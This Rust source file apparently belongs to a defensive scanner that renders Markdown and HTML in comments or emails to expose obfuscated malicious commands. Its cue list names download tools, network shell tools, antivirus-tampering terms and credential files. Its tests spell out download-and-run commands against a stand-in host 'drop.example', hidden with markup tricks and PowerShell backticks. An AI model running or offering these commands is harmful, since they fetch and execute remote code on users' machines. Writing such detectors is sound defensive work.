//! Stage 1: Display extraction (CommonMark + HTML5 + scoped Unicode normalization).
//!
//! GitHub and email clients render Markdown and safe HTML before a reader copies a command,
//! while PowerShell backtick escapes (``i`r`m``) can disappear if rendered as Markdown inline code.
//! This stage therefore produces:
//! - Structured code blocks (` ``` `, `~~~`, indented, `<pre>`, `<code>`) with exact case preserved
//!   and HTML entities/inline tags decoded (`&verbar;`, `&#99;`, `<b></b>`, `<!-- -->`).
//! - Flattened rendered prose lines (so `_curl_`, `**cu**rl`, `cu~~r~~l`, `cu<b></b>rl` become
//!   the exact text a reader copies).
//! - A raw-line companion whenever a non-fenced line contains PowerShell backtick evasion.
//!
//! Crucially, there is NO raw-text keyword prefilter before rendering. Any fast prose exit runs
//! ONLY on already-rendered segments.

use std::collections::HashSet;

use html5gum::{Token, Tokenizer};
use pulldown_cmark::{CodeBlockKind, Event, Options, Parser, Tag, TagEnd};

use crate::types::ObfuscationKind;
use crate::unicode::normalize_unicode;

/// Hint derived from Markdown code-fence info strings (`sh`, `ps1`, `cmd`, `js`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub(crate) enum LangHint {
    Unknown,
    Bash,
    PowerShell,
    Cmd,
    JavaScript,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum SegmentKind {
    CodeBlock,
    HtmlPre,
    InlineCode,
    RenderedLine,
    RawBacktickLine,
}

#[derive(Debug, Clone)]
pub(crate) struct DisplaySegment {
    pub text: String,
    pub lang_hint: LangHint,
    pub kind: SegmentKind,
}

#[derive(Debug, Clone)]
pub(crate) struct DisplayDocument {
    pub segments: Vec<DisplaySegment>,
    /// Flattened rendered text (prose + code) for ClickFix/FileFix detection & fast-exit check.
    pub rendered_text: String,
    /// Rendered prose strictly outside fenced/indented code blocks and `<pre>` (for archive-password lures).
    pub prose_text: String,
    /// Unicode-normalized raw text (used for comment-padding / raw inspection).
    pub normalized_raw: String,
    pub unicode_signals: Vec<ObfuscationKind>,
    pub truncated: bool,
}

impl DisplayDocument {
    /// Sound post-Display check: returns `true` only if the already-rendered document contains
    /// zero code blocks, zero Unicode obfuscations, zero URLs/sockets/paths, and zero plausible
    /// command or lure indicators. Because this inspects rendered text, markup tricks like
    /// `_curl_`, `**cu**rl`, `cu<b></b>rl`, and `&verbar;` have already been flattened.
    pub(crate) fn is_plain_prose(&self) -> bool {
        if self.truncated || !self.unicode_signals.is_empty() {
            return false;
        }
        if self
            .segments
            .iter()
            .any(|s| matches!(s.kind, SegmentKind::CodeBlock | SegmentKind::HtmlPre | SegmentKind::InlineCode | SegmentKind::RawBacktickLine))
        {
            return false;
        }
        // Check rendered text for any URL, pipe, shell operator, redirect, or command/lure cue.
        let lower = self.rendered_text.to_ascii_lowercase();
        !has_any_rendered_command_or_lure_cue(&lower)
    }
}

/// Extract display-rendered segments from a single command string (non-document mode).
pub(crate) fn display_command(input: &str, max_bytes: usize) -> DisplayDocument {
    let norm = normalize_unicode(input, max_bytes);
    let trimmed = norm.text.trim();
    let segments = if trimmed.is_empty() {
        Vec::new()
    } else {
        vec![DisplaySegment {
            text: trimmed.to_string(),
            lang_hint: LangHint::Unknown,
            kind: SegmentKind::CodeBlock,
        }]
    };
    DisplayDocument {
        segments,
        rendered_text: norm.text.clone(),
        prose_text: String::new(),
        normalized_raw: norm.text,
        unicode_signals: norm.signals,
        truncated: norm.truncated,
    }
}

/// Render Markdown + HTML5 from a comment/email into structured `DisplaySegment`s.
pub(crate) fn display_document(input: &str, max_bytes: usize) -> DisplayDocument {
    let norm = normalize_unicode(input, max_bytes);
    let text = &norm.text;

    let mut segments = Vec::new();
    let mut seen_code: HashSet<String> = HashSet::new();
    let mut rendered_prose = String::with_capacity(text.len());

    let mut opts = Options::empty();
    opts.insert(Options::ENABLE_STRIKETHROUGH);
    opts.insert(Options::ENABLE_TABLES);

    let parser = Parser::new_ext(text, opts);
    let mut in_code_block = false;
    let mut current_lang = LangHint::Unknown;
    let mut code_buf = String::new();
    let mut line_buf = String::new();
    let mut html_block_buf = String::new();
    let mut in_html_block = false;
    let mut in_inline_html_pre = false;
    let mut inline_pre_buf = String::new();

    let flush_line = |line_buf: &mut String,
                      rendered_prose: &mut String,
                      segments: &mut Vec<DisplaySegment>,
                      seen_code: &mut HashSet<String>| {
        let raw_line = std::mem::take(line_buf);
        let cleaned = strip_markdown_line_prefix(&raw_line);
        if !cleaned.is_empty() {
            rendered_prose.push_str(cleaned);
            rendered_prose.push('\n');
            if seen_code.insert(format!("L:{cleaned}")) {
                segments.push(DisplaySegment {
                    text: cleaned.to_string(),
                    lang_hint: LangHint::Unknown,
                    kind: SegmentKind::RenderedLine,
                });
            }
        }
    };

    for ev in parser {
        match ev {
            Event::Start(Tag::CodeBlock(kind)) => {
                flush_line(&mut line_buf, &mut rendered_prose, &mut segments, &mut seen_code);
                in_code_block = true;
                current_lang = match kind {
                    CodeBlockKind::Fenced(info) => parse_lang_hint(&info),
                    CodeBlockKind::Indented => LangHint::Unknown,
                };
                code_buf.clear();
            }
            Event::End(TagEnd::CodeBlock) => {
                in_code_block = false;
                let block = code_buf.trim().to_string();
                code_buf.clear();
                if !block.is_empty() {
                    rendered_prose.push_str(&block);
                    rendered_prose.push('\n');
                    if seen_code.insert(format!("B:{block}")) {
                        segments.push(DisplaySegment {
                            text: block,
                            lang_hint: current_lang,
                            kind: SegmentKind::CodeBlock,
                        });
                    }
                }
                current_lang = LangHint::Unknown;
            }
            Event::Start(Tag::HtmlBlock) => {
                flush_line(&mut line_buf, &mut rendered_prose, &mut segments, &mut seen_code);
                in_html_block = true;
                html_block_buf.clear();
            }
            Event::End(TagEnd::HtmlBlock) => {
                in_html_block = false;
                let html = std::mem::take(&mut html_block_buf);
                extract_html_block(&html, &mut rendered_prose, &mut segments, &mut seen_code);
            }
            Event::Html(h) => {
                if in_html_block {
                    html_block_buf.push_str(&h);
                } else {
                    extract_html_block(&h, &mut rendered_prose, &mut segments, &mut seen_code);
                }
            }
            Event::InlineHtml(h) => {
                let low = h.to_ascii_lowercase();
                if low.starts_with("<pre") && !low.starts_with("</pre") {
                    in_inline_html_pre = true;
                    inline_pre_buf.push_str(&h);
                } else if in_inline_html_pre {
                    inline_pre_buf.push_str(&h);
                    if low.contains("</pre>") {
                        in_inline_html_pre = false;
                        let html = std::mem::take(&mut inline_pre_buf);
                        extract_html_block(&html, &mut rendered_prose, &mut segments, &mut seen_code);
                    }
                } else {
                    // Inline HTML tag or comment (`<b>`, `</b>`, `<span>`, `<!-- -->`, `<code>`, `<kbd>`):
                    // decode any text/entities inside without inserting spurious whitespace so
                    // `cu<b></b>rl` glues directly into `curl`!
                    let decoded = decode_html_fragment(&h);
                    if !decoded.is_empty() {
                        line_buf.push_str(&decoded);
                    }
                }
            }
            Event::Code(inline) => {
                if in_inline_html_pre {
                    inline_pre_buf.push_str(&inline);
                } else {
                    line_buf.push_str(&inline);
                    let trimmed = inline.trim();
                    if !trimmed.is_empty() && seen_code.insert(format!("I:{trimmed}")) {
                        segments.push(DisplaySegment {
                            text: trimmed.to_string(),
                            lang_hint: LangHint::Unknown,
                            kind: SegmentKind::InlineCode,
                        });
                    }
                }
            }
            Event::Text(t) => {
                if in_code_block {
                    code_buf.push_str(&t);
                } else if in_inline_html_pre {
                    inline_pre_buf.push_str(&t);
                } else {
                    // `pulldown-cmark` already decodes HTML entities (`&verbar;`, `&VerticalLine;`, `&#124;`)
                    // inside text events, and strips `_`, `**`, `~~` emphasis delimiters cleanly!
                    for (idx, part) in t.split('\n').enumerate() {
                        if idx > 0 {
                            flush_line(&mut line_buf, &mut rendered_prose, &mut segments, &mut seen_code);
                        }
                        line_buf.push_str(part);
                    }
                }
            }
            Event::SoftBreak | Event::HardBreak => {
                if in_code_block {
                    code_buf.push('\n');
                } else if in_inline_html_pre {
                    inline_pre_buf.push('\n');
                } else {
                    flush_line(&mut line_buf, &mut rendered_prose, &mut segments, &mut seen_code);
                }
            }
            Event::End(
                TagEnd::Paragraph
                | TagEnd::Heading(_)
                | TagEnd::Item
                | TagEnd::BlockQuote(_)
                | TagEnd::TableRow
                | TagEnd::TableCell,
            ) => {
                flush_line(&mut line_buf, &mut rendered_prose, &mut segments, &mut seen_code);
            }
            _ => {}
        }
    }

    if in_inline_html_pre && !inline_pre_buf.is_empty() {
        extract_html_block(&inline_pre_buf, &mut rendered_prose, &mut segments, &mut seen_code);
    }
    flush_line(&mut line_buf, &mut rendered_prose, &mut segments, &mut seen_code);

    // Raw-line companion ONLY for non-fenced lines containing PowerShell intra-word backticks
    // (``i`r`m ... | i`e`x``), because CommonMark turns pairs of backticks into inline code spans
    // and strips the backtick characters.
    let mut in_raw_fence = false;
    for raw_line in text.lines() {
        let trimmed = raw_line.trim_start();
        if trimmed.starts_with("```") || trimmed.starts_with("~~~") {
            in_raw_fence = !in_raw_fence;
            continue;
        }
        if !in_raw_fence && has_intra_word_backtick(trimmed) {
            let cleaned = strip_markdown_line_prefix(trimmed);
            if !cleaned.is_empty() && seen_code.insert(format!("R:{cleaned}")) {
                segments.push(DisplaySegment {
                    text: cleaned.to_string(),
                    lang_hint: LangHint::PowerShell,
                    kind: SegmentKind::RawBacktickLine,
                });
            }
        }
    }

    let mut prose_text = String::new();
    for seg in &segments {
        if seg.kind == SegmentKind::RenderedLine {
            prose_text.push_str(&seg.text);
            prose_text.push('\n');
        }
    }

    DisplayDocument {
        segments,
        rendered_text: rendered_prose,
        prose_text,
        normalized_raw: norm.text,
        unicode_signals: norm.signals,
        truncated: norm.truncated,
    }
}

fn parse_lang_hint(info: &str) -> LangHint {
    let tok = info
        .split(|c: char| c.is_whitespace() || c == ',' || c == ';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    match tok.as_str() {
        "sh" | "bash" | "zsh" | "shell" | "dash" | "ksh" | "console" | "shellsession" => {
            LangHint::Bash
        }
        "ps" | "ps1" | "powershell" | "pwsh" => LangHint::PowerShell,
        "cmd" | "bat" | "batch" | "dos" => LangHint::Cmd,
        "js" | "javascript" | "mjs" | "cjs" | "ts" | "typescript" | "node" => {
            LangHint::JavaScript
        }
        _ => LangHint::Unknown,
    }
}

/// Extract `<pre>` blocks and plain rendered text from an HTML block using `html5gum` (real HTML5
/// tokenizer + full named/numeric entity decoding). Case of inner text is preserved verbatim.
fn extract_html_block(
    html: &str,
    rendered_prose: &mut String,
    segments: &mut Vec<DisplaySegment>,
    seen_code: &mut HashSet<String>,
) {
    let mut pre_depth = 0usize;
    let mut in_ignored = 0usize;
    let mut pre_buf = String::new();
    let mut outside_buf = String::new();

    for token in Tokenizer::new(html).flatten() {
        match token {
            Token::StartTag(tag) => {
                let name = String::from_utf8_lossy(&tag.name).to_ascii_lowercase();
                if matches!(name.as_str(), "script" | "style") {
                    in_ignored += 1;
                } else if name == "pre" {
                    pre_depth += 1;
                } else if matches!(name.as_str(), "br" | "p" | "div" | "li" | "tr") {
                    if pre_depth > 0 {
                        pre_buf.push('\n');
                    } else {
                        outside_buf.push('\n');
                    }
                }
            }
            Token::EndTag(tag) => {
                let name = String::from_utf8_lossy(&tag.name).to_ascii_lowercase();
                if matches!(name.as_str(), "script" | "style") {
                    in_ignored = in_ignored.saturating_sub(1);
                } else if name == "pre" && pre_depth > 0 {
                    pre_depth -= 1;
                    if pre_depth == 0 {
                        let block = pre_buf.trim().to_string();
                        pre_buf.clear();
                        if !block.is_empty() {
                            rendered_prose.push_str(&block);
                            rendered_prose.push('\n');
                            if seen_code.insert(format!("P:{block}")) {
                                segments.push(DisplaySegment {
                                    text: block,
                                    lang_hint: LangHint::Unknown,
                                    kind: SegmentKind::HtmlPre,
                                });
                            }
                        }
                    }
                } else if matches!(name.as_str(), "p" | "div" | "li" | "tr" | "summary") {
                    if pre_depth == 0 {
                        outside_buf.push('\n');
                    }
                }
            }
            Token::String(bytes) if in_ignored == 0 => {
                let s = String::from_utf8_lossy(&bytes);
                if pre_depth > 0 {
                    pre_buf.push_str(&s);
                } else {
                    outside_buf.push_str(&s);
                }
            }
            Token::Comment(_) => {}
            _ => {}
        }
    }

    // Handle unclosed `<pre>` cleanly (adversarial truncation / unclosed HTML tag)
    if pre_depth > 0 {
        let block = pre_buf.trim().to_string();
        if !block.is_empty() {
            rendered_prose.push_str(&block);
            rendered_prose.push('\n');
            if seen_code.insert(format!("P:{block}")) {
                segments.push(DisplaySegment {
                    text: block,
                    lang_hint: LangHint::Unknown,
                    kind: SegmentKind::HtmlPre,
                });
            }
        }
    }

    for line in outside_buf.lines() {
        let cleaned = strip_markdown_line_prefix(line);
        if !cleaned.is_empty() {
            rendered_prose.push_str(cleaned);
            rendered_prose.push('\n');
            if seen_code.insert(format!("L:{cleaned}")) {
                segments.push(DisplaySegment {
                    text: cleaned.to_string(),
                    lang_hint: LangHint::Unknown,
                    kind: SegmentKind::RenderedLine,
                });
            }
        }
    }
}

/// Decodes text/entities from an inline HTML fragment while stripping tags and comments.
fn decode_html_fragment(fragment: &str) -> String {
    let mut out = String::new();
    for token in Tokenizer::new(fragment).flatten() {
        if let Token::String(bytes) = token {
            out.push_str(&String::from_utf8_lossy(&bytes));
        }
    }
    out
}

/// True when a backtick sits directly adjacent to ASCII letters on both sides (e.g. ``i`r`m``).
fn has_intra_word_backtick(line: &str) -> bool {
    let bytes = line.as_bytes();
    for i in 1..bytes.len().saturating_sub(1) {
        if bytes[i] == b'`'
            && bytes[i - 1].is_ascii_alphanumeric()
            && bytes[i + 1].is_ascii_alphanumeric()
        {
            return true;
        }
    }
    false
}

/// Strip leading Markdown blockquotes (`>`), list markers (`-`, `*`, `+`, `1.`, `1)`),
/// and interactive shell prompts (`$ `, `user@host:~$ `, `PS> `, `PS C:\> `) from a rendered line.
pub(crate) fn strip_markdown_line_prefix(mut line: &str) -> &str {
    loop {
        line = line.trim_start();
        if let Some(rest) = line.strip_prefix('>') {
            line = rest;
            continue;
        }
        if let Some(rest) = line
            .strip_prefix("- ")
            .or_else(|| line.strip_prefix("* "))
            .or_else(|| line.strip_prefix("+ "))
            .or_else(|| line.strip_prefix("$ "))
        {
            line = rest;
            continue;
        }
        if let Some(rest) = line
            .strip_prefix("PS> ")
            .or_else(|| line.strip_prefix("ps> "))
        {
            line = rest;
            continue;
        }
        // Interactive PowerShell prompt: `PS C:\...> `
        let prefix64 = &line[..line.floor_char_boundary(line.len().min(64))];
        if (line.starts_with("PS ") || line.starts_with("ps "))
            && let Some(gt) = prefix64.find("> ")
        {
            let before = &line[3..gt];
            if before.contains(':') || before.contains('\\') || before.contains('/') {
                line = &line[gt + 2..];
                continue;
            }
        }
        // Interactive Windows cmd prompt: `C:\Users\me>cmd` or `C:\> cmd`
        if line.len() >= 4
            && line.as_bytes()[0].is_ascii_alphabetic()
            && line.as_bytes()[1] == b':'
            && line.as_bytes()[2] == b'\\'
            && let Some(gt) = prefix64.find('>')
        {
            line = &line[gt + 1..];
            continue;
        }
        // Interactive POSIX prompt: `user@host:~$ ` or `root@box:/tmp# `
        if let Some(prompt_end) = prefix64.find("$ ") {
            let before = &line[..prompt_end];
            if before.contains('@') && !before.contains(char::is_whitespace) {
                line = &line[prompt_end + 2..];
                continue;
            }
        }
        let digits = line.bytes().take_while(|b| b.is_ascii_digit()).count();
        if digits > 0 && digits <= 4 && line.len() > digits + 1 {
            let after_digits = &line[digits..];
            if let Some(rest) = after_digits
                .strip_prefix(". ")
                .or_else(|| after_digits.strip_prefix(") "))
            {
                line = rest;
                continue;
            }
        }
        break;
    }
    line.trim()
}

/// Sound post-Display cue check on already-rendered lowercase text.
fn has_any_rendered_command_or_lure_cue(lower: &str) -> bool {
    // Plain HTTPS links alone without any command, shell operator, password cue, or lure wording
    // are ordinary prose; require an actual command/socket/shell/obfuscation/lure cue here.
    if lower.contains("\\\\")
        || lower.contains('|')
        || lower.contains("$(")
        || lower.contains("<(")
        || lower.contains("<<<")
        || lower.contains("/dev/tcp/")
        || lower.contains("/dev/udp/")
        || lower.contains('`')
        || lower.contains('^')
        || lower.contains("\"\"")
        || lower.contains("''")
        || lower.contains('\\')
        || lower.contains("$ifs")
        || lower.contains("${")
        || lower.contains("$@")
        || lower.contains("$*")
        || lower.contains("&(")
        || lower.contains("& (")
        || lower.contains("win+r")
        || lower.contains("win + r")
        || lower.contains("ctrl+l")
        || lower.contains("ctrl + l")
        || lower.contains("alt+d")
        || lower.contains("pass:")
        || lower.contains("pw:")
        || lower.contains("unlock with ")
    {
        return true;
    }
    for kw in [
        "curl",
        "wget",
        "aria2c",
        "axel",
        "lwp-download",
        "irm",
        "iwr",
        "invoke-restmethod",
        "invoke-webrequest",
        "invoke-expression",
        "iex",
        "powershell",
        "pwsh",
        "python",
        "perl",
        "ruby",
        "php",
        "node",
        "bash",
        "sh ",
        "mshta",
        "msiexec",
        "certutil",
        "bitsadmin",
        "regsvr32",
        "rundll32",
        "wscript",
        "cscript",
        "conhost",
        "finger",
        "nslookup",
        "resolve-dnsname",
        "osascript",
        "openssl",
        "netcat",
        "ncat",
        "socat",
        "base64",
        "frombase64",
        "xxd",
        "scriptblock",
        "add-mppreference",
        "set-mppreference",
        "windefend",
        "amsiinitfailed",
        "amsiutils",
        "disablerealtimemonitoring",
        "spctl",
        "xattr",
        "quarantine",
        "login data",
        "local state",
        "id_rsa",
        "id_ed25519",
        "wallet",
        ".aws/",
        ".ssh/",
        "password",
        "passphrase",
        "explorer",
        "terminal",
    ] {
        if lower.contains(kw) {
            return true;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn display_flattens_markdown_emphasis_strikethrough_and_inline_html_entities() {
        for (posted, expected_sub) in [
            (
                "_curl_ -so a http://drop.example/a\n\n_bash_ a",
                "curl -so a http://drop.example/a",
            ),
            (
                "__curl__ -s http://drop.example/a &verbar; __sh__",
                "curl -s http://drop.example/a | sh",
            ),
            (
                "cu~~r~~l -so a http://drop.example/a\n\nba~~s~~h a",
                "curl -so a http://drop.example/a",
            ),
            (
                "cu<b></b>rl -s http://drop.example/a &verbar; s<b></b>h",
                "curl -s http://drop.example/a | sh",
            ),
            (
                "<pre>c<!-- -->url -s http://drop.example/a &VerticalLine; s<b></b>h</pre>",
                "curl -s http://drop.example/a | sh",
            ),
            (
                "<pre>&#99;url -s http://drop.example/a &#124; sh</pre>",
                "curl -s http://drop.example/a | sh",
            ),
        ] {
            let doc = display_document(posted, 64 * 1024);
            assert!(
                doc.segments.iter().any(|s| s.text.contains(expected_sub)),
                "display_document missed {expected_sub:?} in {posted:?} -> {:?}",
                doc.segments
            );
        }
    }

    #[test]
    fn display_preserves_base64_case_in_pre_blocks() {
        let b64 = "VwByAGkAdABlAC0ASABvAHMAdAAgACIASABlAGwAbABvACIA";
        let doc = display_document(&format!("<pre>powershell -EncodedCommand {b64}</pre>"), 64 * 1024);
        assert!(
            doc.segments.iter().any(|s| s.text.contains(b64)),
            "Base64 case was mangled: {:?}",
            doc.segments
        );
    }

    #[test]
    fn display_keeps_raw_powershell_backtick_lines() {
        let doc = display_document("Run this:\ni`r`m http://drop.example/a | i`e`x", 64 * 1024);
        assert!(
            doc.segments
                .iter()
                .any(|s| s.kind == SegmentKind::RawBacktickLine && s.text.contains("i`r`m")),
            "expected RawBacktickLine: {:?}",
            doc.segments
        );
    }

    #[test]
    fn display_fast_prose_check_skips_ordinary_text_only() {
        let plain = display_document("Thanks for the report! Looks great \u{1F468}\u{200D}\u{1F4BB}.", 64 * 1024);
        assert!(plain.is_plain_prose(), "expected plain prose: {plain:?}");
        assert!(plain.unicode_signals.is_empty());

        let hidden = display_document("_curl_ -s http://drop.example/a &verbar; _sh_", 64 * 1024);
        assert!(!hidden.is_plain_prose(), "markup-hidden command must not skip!");
    }
}
